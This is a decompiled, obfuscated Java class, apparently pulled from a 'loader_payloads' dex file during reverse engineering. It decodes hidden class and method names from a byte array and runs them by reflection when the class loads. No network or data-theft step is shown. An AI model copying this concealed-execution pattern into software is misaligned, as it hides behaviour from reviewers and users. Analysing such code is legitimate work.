package o;

/* JADX INFO: loaded from: C:\Users\wasak\Documents\Codex\2026-09-26\new-chat-2\work\cdm_bridge\build\loader_payloads\b-0.dex */
public class dSL {
    private static final byte[] $$a = {109, 58, -105, 6, -60, 59, -12, 36};
    private static final int $$b = 129;
    static int c = 0;
    static int b = 1;

    public static native long a();

    private static void d(int i, short s, short s2, Object[] objArr) {
        int i2 = (s * 12) + 99;
        int i3 = 7 - (i * 4);
        byte[] bArr = $$a;
        int i4 = s2 * 4;
        byte[] bArr2 = new byte[i4 + 1];
        int i5 = -1;
        if (bArr == null) {
            i2 = (i4 + i2) - 5;
        }
        while (true) {
            i5++;
            i3++;
            bArr2[i5] = (byte) i2;
            if (i5 == i4) {
                objArr[0] = new String(bArr2, 0);
                return;
            }
            i2 = (i2 + bArr[i3]) - 5;
        }
    }

    static {
        byte b2 = (byte) (129 & 7);
        byte b3 = b2;
        try {
            Object[] objArr = new Object[1];
            d(b2, b3, b3, objArr);
            Class<?> cls = Class.forName((String) objArr[0]);
            byte b4 = (byte) 0;
            byte b5 = b4;
            Object[] objArr2 = new Object[1];
            d(b4, b5, b5, objArr2);
            cls.getMethod((String) objArr2[0], null).invoke(null, null);
            int i = 71 % 128;
            int i2 = 71 % 2;
        } catch (Throwable th) {
            Throwable cause = th.getCause();
            if (cause == null) {
                throw th;
            }
            throw cause;
        }
    }
}
